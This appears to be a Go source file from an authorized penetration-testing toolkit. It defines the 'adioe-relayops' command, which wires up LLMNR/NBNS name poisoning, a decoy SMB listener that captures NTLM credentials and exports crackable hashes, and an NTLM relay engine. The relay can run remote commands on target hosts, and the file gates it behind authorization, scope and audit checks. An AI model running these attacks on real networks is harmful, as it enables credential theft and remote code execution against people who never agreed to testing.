// Package relayops implements the adioe-relayops CLI: name poisoning,
// capture-only SMB listeners and an SMB2 NTLM relay engine.
package relayops

import (
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/Ganron007/AD-IOE/internal/adapters/naming"
	"github.com/Ganron007/AD-IOE/internal/adapters/smb"
	"github.com/Ganron007/AD-IOE/internal/cli"
	"github.com/Ganron007/AD-IOE/internal/core/fsutil"
	"github.com/Ganron007/AD-IOE/internal/core/model"
	"github.com/Ganron007/AD-IOE/internal/core/policy"
	corews "github.com/Ganron007/AD-IOE/internal/core/workspace"
	"github.com/Ganron007/AD-IOE/internal/packs/operate/internal/oprun"
)

func Run(args []string, stdout, stderr io.Writer) int {
	rest, ok := cli.PrepareGlobalArgs(args, stderr)
	if !ok {
		return cli.ExitUsage
	}
	args = rest
	if len(args) == 0 {
		usage(stderr)
		return cli.ExitUsage
	}
	switch args[0] {
	case "poison":
		return runPoison(args[1:], stdout, stderr)
	case "listen":
		return runListen(args[1:], stdout, stderr)
	case "relay":
		return runRelay(args[1:], stdout, stderr)
	case "version", "--version", "-v":
		fmt.Fprintf(stdout, "adioe-relayops %s\n", cli.Version)
		return cli.ExitOK
	case "help", "-h", "--help":
		usage(stdout)
		return cli.ExitOK
	default:
		fmt.Fprintf(stderr, "unknown command %q\n\n", args[0])
		usage(stderr)
		return cli.ExitUsage
	}
}

func usage(w io.Writer) {
	fmt.Fprint(w, `adioe-relayops — poisoning, capture and relay (operate; high risk)

Usage:
  adioe-relayops poison [flags] --llmnr-addr <ip> --llmnr-ip <ip> [--nbns-addr <addr> --nbns-ip <ip>] --name <name>
  adioe-relayops listen [flags] --listen <addr> [--output <jsonl>] [--export-hashes]
  adioe-relayops relay  [flags] --listen <addr> --target <ip> --action shares|exec|local-admins
                          (or --transport rpc --uuid <UUID> --opnum <n> --stub <hex>)
  adioe-relayops version

Common flags: -w/--workspace <engagement>, --authorized, --dry-run, --duration <duration>,
  --debug, --quiet, --no-color, --save-secrets, --fail-on <severity>.
Relay flags: --no-dedup, --service-name <name> (default AdioeRelay, removed after exec),
  --export-hashes [--hashcat-output <file>].
Secret flags: --export-hashes on decoy/listen emits crackable 5500/5600 lines (default off).
Exit codes: 0 ok, 1 error, 2 usage, 3 policy denied, 4 verification failed.
`)
}

func newFlagSet(name, usageLine string, stderr io.Writer) *flag.FlagSet {
	fs := flag.NewFlagSet(name, flag.ContinueOnError)
	fs.SetOutput(stderr)
	fs.Usage = func() { fmt.Fprintln(stderr, usageLine) }
	return fs
}

type common struct {
	wsDir      string
	authorized bool
	dryRun     bool
	duration   time.Duration
}

func registerCommon(fs *flag.FlagSet, c *common) {
	fs.StringVar(&c.wsDir, "workspace", "", "engagement workspace")
	fs.StringVar(&c.wsDir, "w", "", "engagement workspace (alias)")
	fs.BoolVar(&c.authorized, "authorized", false, "explicit authorization")
	fs.BoolVar(&c.dryRun, "dry-run", false, "policy check only")
	fs.DurationVar(&c.duration, "duration", 0, "run duration (0 = until signal)")
}

func capability(id, summary string, targets []string) policy.Capability {
	return policy.Capability{ID: id, Tool: "adioe-relayops", Pillar: policy.PillarOperate, Summary: summary, Mutation: model.MutationWrite, TargetKinds: []string{"smb", "udp"}, RequiresEngagement: true, RequiresScope: true, Risk: "high"}
}

// eventAudit serializes runtime audit error reporting and counts failed
// AppendAudit calls so callback-based listeners can surface them at exit.
type eventAudit struct {
	mu      sync.Mutex
	stderr  io.Writer
	dropped int
	lastErr error
}

func (a *eventAudit) append(w *corews.Workspace, rec corews.AuditRecord) {
	if w == nil {
		return
	}
	if _, err := w.AppendAudit(rec); err != nil {
		a.mu.Lock()
		a.dropped++
		a.lastErr = err
		if a.stderr != nil {
			fmt.Fprintf(a.stderr, "error: audit write failed: %v\n", err)
		}
		a.mu.Unlock()
	}
}

func (a *eventAudit) err() error {
	a.mu.Lock()
	defer a.mu.Unlock()
	if a.dropped == 0 {
		return nil
	}
	return fmt.Errorf("%d audit write(s) failed: %w", a.dropped, a.lastErr)
}

func (a *eventAudit) result(base string) string {
	a.mu.Lock()
	defer a.mu.Unlock()
	if a.dropped == 0 {
		return base
	}
	return fmt.Sprintf("%s (audit_errors=%d)", base, a.dropped)
}

// eventWriter guards JSONL encoder writes and records write failures so they
// are surfaced instead of being dropped.
type eventWriter struct {
	mu      sync.Mutex
	file    *os.File
	stderr  io.Writer
	dropped int
	lastErr error
}

func (w *eventWriter) encode(v any) {
	w.mu.Lock()
	defer w.mu.Unlock()
	if w.file == nil {
		return
	}
	if err := json.NewEncoder(w.file).Encode(v); err != nil {
		w.dropped++
		w.lastErr = err
		if w.stderr != nil {
			fmt.Fprintf(w.stderr, "error: write JSONL event: %v\n", err)
		}
	}
}

func (w *eventWriter) err() error {
	w.mu.Lock()
	defer w.mu.Unlock()
	if w.dropped == 0 {
		return nil
	}
	return fmt.Errorf("%d JSONL event write(s) failed: %w", w.dropped, w.lastErr)
}

func runPoison(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("poison", "usage: adioe-relayops poison [flags] --llmnr-addr <ip> --llmnr-ip <ip> [--nbns-addr <addr> --nbns-ip <ip>] --name <name>", stderr)
	var c common
	registerCommon(fs, &c)
	llmnrAddr := fs.String("llmnr-addr", "", "local IPv4 bind address for LLMNR")
	llmnrIP := fs.String("llmnr-ip", "", "IPv4 address to return in LLMNR answers")
	nbnsAddr := fs.String("nbns-addr", "", "NBNS listen address")
	nbnsIP := fs.String("nbns-ip", "", "NBNS spoof IPv4 address")
	var names cli.StringList
	fs.Var(&names, "name", "name allowlist entry (repeatable)")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	llmnrEnabled := strings.TrimSpace(*llmnrIP) != "" || strings.TrimSpace(*llmnrAddr) != ""
	nbnsEnabled := strings.TrimSpace(*nbnsAddr) != "" || strings.TrimSpace(*nbnsIP) != ""
	if fs.NArg() != 0 || (!llmnrEnabled && !nbnsEnabled) {
		fmt.Fprintln(stderr, "error: --llmnr-addr/--llmnr-ip or both --nbns-addr and --nbns-ip are required")
		return cli.ExitUsage
	}
	if llmnrEnabled && (net.ParseIP(*llmnrAddr) == nil || net.ParseIP(*llmnrAddr).To4() == nil || net.ParseIP(*llmnrIP) == nil || net.ParseIP(*llmnrIP).To4() == nil) {
		fmt.Fprintln(stderr, "error: --llmnr-addr and --llmnr-ip must be IPv4 addresses")
		return cli.ExitUsage
	}
	if nbnsEnabled && (strings.TrimSpace(*nbnsAddr) == "" || net.ParseIP(*nbnsIP) == nil || net.ParseIP(*nbnsIP).To4() == nil) {
		fmt.Fprintln(stderr, "error: --nbns-addr and --nbns-ip are required together and --nbns-ip must be IPv4")
		return cli.ExitUsage
	}
	if len(naming.NormalizeNames(names)) == 0 {
		fmt.Fprintln(stderr, "error: at least one --name is required")
		return cli.ExitUsage
	}
	target := *llmnrAddr
	if target == "" {
		target = *nbnsAddr
	}
	var endpoints []policy.Endpoint
	if llmnrEnabled {
		endpoints = append(endpoints, policy.Endpoint{Host: *llmnrAddr, Port: 5355})
	}
	if *nbnsAddr != "" {
		ep, eerr := endpointFromAddr(*nbnsAddr, 137)
		if eerr != nil {
			fmt.Fprintf(stderr, "error: invalid --nbns-addr: %v\n", eerr)
			return cli.ExitUsage
		}
		endpoints = append(endpoints, ep)
	}
	return oprun.ExecutePinned(oprun.Spec{Capability: capability("operate.relayops.poison", "LLMNR/NBNS name poisoning", []string{target}), WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Targets: []string{target}, Endpoints: endpoints, Args: args}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		llmnrBind, nbnsBind := *llmnrAddr, *nbnsAddr
		if h, ok := approvedHostFor(approved, *llmnrAddr); ok {
			llmnrBind = h
		}
		if addr, ok := approvedAddrFor(approved, *nbnsAddr, 137); ok {
			nbnsBind = addr
		}
		var listeners []*naming.Listener
		audits := &eventAudit{stderr: stderr}
		if llmnrBind != "" {
			l, err := naming.StartLLMNR(net.ParseIP(*llmnrIP), net.ParseIP(llmnrBind), naming.NormalizeNames(names), func(e naming.NameEvent) {
				audits.append(w, corews.AuditRecord{CapabilityID: "operate.relayops.poison.event", Mutation: string(model.MutationWrite), Profile: w.Profile, Targets: []string{e.Source}, Result: e.Protocol + " query " + e.Query})
			})
			if err != nil {
				return "", nil, err
			}
			listeners = append(listeners, l)
			defer l.Close()
		}
		if nbnsBind != "" {
			l, err := naming.StartNBNS(nbnsBind, net.ParseIP(*nbnsIP), naming.NormalizeNames(names), nil)
			if err != nil {
				return "", nil, err
			}
			listeners = append(listeners, l)
			defer l.Close()
		}
		cli.WaitDuration(c.duration)
		result := audits.result("name poisoning listeners stopped")
		if err := audits.err(); err != nil {
			return result, nil, err
		}
		return result, nil, nil
	})
}

func runListen(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("listen", "usage: adioe-relayops listen [flags] --listen <addr> [--output <jsonl>]", stderr)
	var c common
	registerCommon(fs, &c)
	listen := fs.String("listen", "", "SMB2 listen address")
	output := fs.String("output", "", "JSONL output file")
	serverName := fs.String("name", "DECOY", "server name")
	domain := fs.String("domain", "LAB", "domain name")
	exportHashes := fs.Bool("export-hashes", false, "include crackable NTLM hashcat lines (5500/5600) in JSONL output")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || strings.TrimSpace(*listen) == "" {
		fmt.Fprintln(stderr, "error: --listen is required")
		return cli.ExitUsage
	}
	target := hostFromAddr(*listen)
	listenEP, lerr := endpointFromAddr(*listen, 445)
	if lerr != nil {
		fmt.Fprintf(stderr, "error: invalid --listen: %v\n", lerr)
		return cli.ExitUsage
	}
	return oprun.ExecutePinned(oprun.Spec{Capability: capability("operate.relayops.listen", "Capture-only SMB listener", []string{target}), WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Targets: []string{target}, Endpoints: []policy.Endpoint{listenEP}, Args: args}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		bindAddr := *listen
		if len(approved) > 0 && approved[0].Port > 0 {
			bindAddr = approved[0].DialAddress()
		}
		var file *os.File
		var err error
		if *output != "" {
			file, err = fsutil.OpenPrivateAppend(*output)
			if err != nil {
				return "", nil, err
			}
			defer file.Close()
		}
		writer := &eventWriter{file: file, stderr: stderr}
		audits := &eventAudit{stderr: stderr}
		sensor, err := smb.StartSensor(smb.SensorOptions{SMB2Addr: bindAddr, ServerName: *serverName, DomainName: *domain, Shares: map[string]map[string]string{"Public": {"readme.txt": "decoy"}}, ExportHashes: *exportHashes, OnCredential: func(c smb.CredentialView) {
			writer.encode(map[string]any{"type": "ntlm_capture", "credential": c})
			audits.append(w, corews.AuditRecord{CapabilityID: "operate.relayops.capture", Mutation: string(model.MutationRead), Profile: w.Profile, Targets: []string{c.RemoteAddr}, Result: "captured " + c.Domain + "\\" + c.Username})
		}})
		if err != nil {
			return "", nil, err
		}
		defer sensor.Close()
		cli.WaitDuration(c.duration)
		eventErr := errors.Join(audits.err(), writer.err())
		result := audits.result("capture listener stopped")
		var artifacts []string
		if *output != "" {
			artifacts = []string{*output}
		}
		if eventErr != nil {
			return result, artifacts, eventErr
		}
		return result, artifacts, nil
	})
}

func runRelay(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("relay", "usage: adioe-relayops relay [flags] --listen <addr> --target <ip> --action shares|exec|local-admins", stderr)
	var c common
	registerCommon(fs, &c)
	listen := fs.String("listen", "", "SMB2 listen address")
	target := fs.String("target", "", "target IPv4 address")
	action := fs.String("action", "shares", "relay action")
	command := fs.String("command", "", "command for exec action")
	output := fs.String("output", "", "JSONL event output")
	transport := fs.String("transport", "smb", "relay transport: smb or rpc")
	rpcPort := fs.Int("rpc-port", 135, "DCE/RPC target port")
	uuid := fs.String("uuid", "", "DCE/RPC interface UUID")
	major := fs.Uint("major", 1, "DCE/RPC major version")
	minor := fs.Uint("minor", 0, "DCE/RPC minor version")
	opnum := fs.Uint("opnum", 0, "DCE/RPC opnum")
	stubHex := fs.String("stub", "", "DCE/RPC stub hex")
	serviceName := fs.String("service-name", "AdioeRelay", "temporary service name for exec action")
	noDedup := fs.Bool("no-dedup", false, "relay duplicate (domain,username,target) attempts")
	exportHashes := fs.Bool("export-hashes", false, "write crackable NTLM hashcat lines (5500/5600) to a 0600 file")
	hashcatOutput := fs.String("hashcat-output", "", "hashcat output file (default <workspace>/exports/relay-hashes.txt)")
	confirmed := fs.Bool("confirm", false, "confirm destructive relay action")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || strings.TrimSpace(*listen) == "" || net.ParseIP(*target) == nil {
		fmt.Fprintln(stderr, "error: --listen and a literal --target IP are required")
		return cli.ExitUsage
	}
	switch *action {
	case "shares", "exec", "local-admins":
	default:
		fmt.Fprintf(stderr, "error: invalid --action %q (shares, exec or local-admins)\n", *action)
		return cli.ExitUsage
	}
	if *transport != "smb" && *transport != "rpc" {
		fmt.Fprintf(stderr, "error: invalid --transport %q (smb or rpc)\n", *transport)
		return cli.ExitUsage
	}
	if *rpcPort < 1 || *rpcPort > 65535 || *major > 0xffff || *minor > 0xffff || *opnum > 0xffff {
		fmt.Fprintln(stderr, "error: --rpc-port, --major, --minor and --opnum are out of range")
		return cli.ExitUsage
	}
	if *action == "exec" && strings.TrimSpace(*command) == "" {
		fmt.Fprintln(stderr, "error: --command is required for exec")
		return cli.ExitUsage
	}
	if *transport == "rpc" && strings.TrimSpace(*uuid) == "" {
		fmt.Fprintln(stderr, "error: --uuid is required for RPC relay")
		return cli.ExitUsage
	}
	if strings.TrimSpace(*hashcatOutput) != "" && !*exportHashes {
		fmt.Fprintln(stderr, "error: --hashcat-output requires --export-hashes")
		return cli.ExitUsage
	}
	stub, err := hex.DecodeString(strings.TrimSpace(*stubHex))
	if err != nil {
		fmt.Fprintf(stderr, "error: invalid --stub hex: %v\n", err)
		return cli.ExitUsage
	}
	listenHost := hostFromAddr(*listen)
	relayCap := capability("operate.relayops.relay", "NTLM relay engine", []string{listenHost, *target})
	relayCap.Mutation = model.MutationDestructive
	relayCap.Risk = "critical"
	listenEP, lerr := endpointFromAddr(*listen, 445)
	if lerr != nil {
		fmt.Fprintf(stderr, "error: invalid --listen: %v\n", lerr)
		return cli.ExitUsage
	}
	targetPort := 445
	if *transport == "rpc" {
		targetPort = *rpcPort
	}
	return oprun.ExecutePinned(oprun.Spec{Capability: relayCap, WorkspaceDir: c.wsDir, Authorized: c.authorized, Confirmed: *confirmed, DryRun: c.dryRun, Targets: []string{listenHost, *target}, Endpoints: []policy.Endpoint{listenEP, policy.Endpoint{Host: *target, Port: targetPort}}, Args: args}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		bindAddr := *listen
		if len(approved) > 0 && approved[0].Host == listenHost && approved[0].Port > 0 {
			bindAddr = approved[0].DialAddress()
		}
		var targetEP policy.Endpoint
		for _, ep := range approved {
			if ep.Host == *target {
				targetEP = ep
				break
			}
		}
		if targetEP.Host == "" {
			return "", nil, fmt.Errorf("policy allowed target but returned no pinned endpoint")
		}
		pinnedTarget := targetEP.DialHost()
		var file *os.File
		var err error
		if *output != "" {
			file, err = fsutil.OpenPrivateAppend(*output)
			if err != nil {
				return "", nil, err
			}
			defer file.Close()
		}
		writer := &eventWriter{file: file, stderr: stderr}
		audits := &eventAudit{stderr: stderr}
		hashPath := ""
		if *exportHashes {
			hashPath = strings.TrimSpace(*hashcatOutput)
			if hashPath == "" {
				hashPath = filepath.Join(w.Path(), "exports", "relay-hashes.txt")
			}
		}
		var hashMu sync.Mutex
		var hashLines []string
		relay, err := smb.StartRelay(smb.RelayOptions{ListenAddr: bindAddr, TargetHost: pinnedTarget, Action: *action, Command: *command, AuthorizePort: func(_ string, port int) error {
			_, err := (&policy.Gate{}).AuthorizePort(w, targetEP, port)
			return err
		}, OnEvent: func(e smb.RelayEvent) {
			if hashPath != "" && e.HashcatLine != "" {
				hashMu.Lock()
				hashLines = append(hashLines, e.HashcatLine)
				hashMu.Unlock()
			}
			writer.encode(e)
			audits.append(w, corews.AuditRecord{CapabilityID: "operate.relayops.relay.event", Mutation: string(model.MutationWrite), Profile: w.Profile, Targets: []string{*target}, Result: e.Identity + " " + e.Result})
		}, Transport: *transport, RPCPort: *rpcPort, InterfaceUUID: *uuid, InterfaceMajor: uint16(*major), InterfaceMinor: uint16(*minor), Opnum: uint16(*opnum), Stub: stub, NoDedup: *noDedup, ServiceName: *serviceName, ExportHashes: *exportHashes})
		if err != nil {
			return "", nil, err
		}
		defer relay.Close()
		cli.WaitDuration(c.duration)
		hashMu.Lock()
		lines := append([]string(nil), hashLines...)
		hashMu.Unlock()
		var hashWriteErr error
		if hashPath != "" {
			payload := []byte{}
			if len(lines) > 0 {
				payload = []byte(strings.Join(lines, "\n") + "\n")
			}
			if err := fsutil.WriteFileAtomic0600(hashPath, payload); err != nil {
				hashWriteErr = fmt.Errorf("write hashcat output: %w", err)
			}
		}
		eventErr := errors.Join(audits.err(), writer.err(), hashWriteErr)
		result := audits.result("relay listener stopped")
		var artifacts []string
		if *output != "" {
			artifacts = append(artifacts, *output)
		}
		if hashPath != "" {
			artifacts = append(artifacts, hashPath)
		}
		if eventErr != nil {
			return result, artifacts, eventErr
		}
		return result, artifacts, nil
	})
}

func approvedHostFor(approved []policy.Endpoint, host string) (string, bool) {
	target := strings.Trim(strings.TrimSpace(host), "[]")
	for _, ep := range approved {
		if strings.EqualFold(ep.Host, target) {
			return ep.DialHost(), true
		}
	}
	return "", false
}

func approvedAddrFor(approved []policy.Endpoint, addr string, defaultPort int) (string, bool) {
	host, port := addr, defaultPort
	if h, p, err := net.SplitHostPort(addr); err == nil {
		host = h
		if parsed, perr := strconv.Atoi(p); perr == nil {
			port = parsed
		}
	}
	for _, ep := range approved {
		if strings.EqualFold(ep.Host, host) && ep.Port == port {
			if ep.Port == 0 {
				return addr, true
			}
			return ep.DialAddress(), true
		}
	}
	return "", false
}

func hostFromAddr(addr string) string {
	if h, _, err := net.SplitHostPort(addr); err == nil {
		return h
	}
	return addr
}

func endpointFromAddr(addr string, defaultPort int) (policy.Endpoint, error) {
	addr = strings.TrimSpace(addr)
	if addr == "" {
		return policy.Endpoint{}, fmt.Errorf("address is empty")
	}
	if host, portText, err := net.SplitHostPort(addr); err == nil {
		port, perr := strconv.Atoi(portText)
		if perr != nil || port < 0 || port > 65535 {
			return policy.Endpoint{}, fmt.Errorf("invalid port %q", portText)
		}
		if strings.TrimSpace(host) == "" {
			return policy.Endpoint{}, fmt.Errorf("host is empty")
		}
		return policy.Endpoint{Host: host, Port: port}, nil
	}
	return policy.Endpoint{Host: addr, Port: defaultPort}, nil
}
